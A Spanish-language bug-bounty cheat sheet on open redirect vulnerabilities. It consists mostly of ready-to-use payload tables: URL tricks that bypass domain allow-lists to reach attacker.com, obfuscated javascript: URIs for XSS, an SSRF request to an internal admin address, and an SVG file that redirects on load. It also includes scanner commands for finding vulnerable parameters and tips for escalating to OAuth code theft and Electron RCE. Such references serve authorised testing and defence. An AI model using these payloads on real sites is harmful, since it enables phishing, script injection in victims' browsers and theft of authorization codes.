# Open Redirect

> [!tip]- Referencia rápida
> - Open redirect solo suele ser **P4/informativo** → escalar a XSS, SSRF u OAuth token theft
> - Probar `javascript:` URI en todos los parámetros de redirección
> - Combinar con OAuth: open redirect en `redirect_uri` → robo de authorization codes
> - Electron + `nodeIntegration` habilitado → puede escalar a **RCE**

## Bypass de validación de dominio

| Técnica | Payload |
|---|---|
| Subdominio | `https://allowed_domain.attacker.com` |
| Credentials en URL | `https://allowed_domain@attacker.com` |
| Fragment | `https://attacker.com#allowed_domain` |
| Query param | `https://attacker.com?allowed_domain` |
| Backslash | `https://attacker.com\allowed_domain` |
| Multiple slashes | `http:///////////attacker.com` |
| Backslash mixto | `http:\\attacker.com` |
| AMP redirect | `https://google.com/amp/s/attacker.com` |

## Escalación a XSS (`javascript:` URI)

| Técnica | Payload |
|---|---|
| Básico | `javascript:alert(1)` |
| Null byte | `java%00script:alert(1)` |
| Newline | `java%0Ascript:alert(1)` |
| Tab | `java&Tab;script:alert(1)` |
| Double encoding | `javascript://%250Aalert(1)` |
| Whitespace+tab | `%09Jav%09ascript:alert(document.domain)` |
| Con dominio whitelisted | `javascript://https://whitelisted.com/?z=%0Aalert(1)` |
| jaVAscript+dominio | `jaVAscript://whitelisted.com//%0d%0aalert(1);//` |

> [!bug]- Payloads avanzados
> **Path parameter → SSRF**
> ```
> /product/nextProduct?path=http://192.168.0.12:8080/admin
> ```
> **SVG upload redirect**
> ```xml
> <?xml version="1.0" standalone="yes"?>
> <svg onload="window.location='http://attacker.com'" xmlns="http://www.w3.org/2000/svg"></svg>
> ```
> **DOM-based** (buscar `location.href = param` en JS)
> ```
> https://target.com/post?postId=4&url=https://attacker.com/
> ```
> **Encoded avanzado**
> ```
> %26%2302java%26%23115cript:alert(document.domain)
> ```

> [!example]- Parámetros comunes vulnerables
> **Redirección:** `next`, `url`, `redirect`, `redirect_uri`, `return`, `returnTo`, `continue`, `dest`, `destination`, `redir`, `go`, `forward`, `checkout_url`, `callback_url`
> **Login/logout:** `login`, `logout`, `return_path`, `return_to`, `service`
> **Recursos:** `image_url`, `src`, `link`, `location`, `uri`, `u`

> [!danger]- Herramientas
> **Oralyzer** — scanner automatizado
> ```bash
> python3 oralyzer.py -l urls.txt
> ```
> **gau + grep** — URLs históricas con parámetros vulnerables
> ```bash
> echo "target.com" | gau | grep -iE "(redirect|url|next|return|go)="
> ```

---
**Relacionado:** [[Open Redirect - Diccionario]] · [Fuente](https://bblabs.es/academy/diccionario/open-redirect)

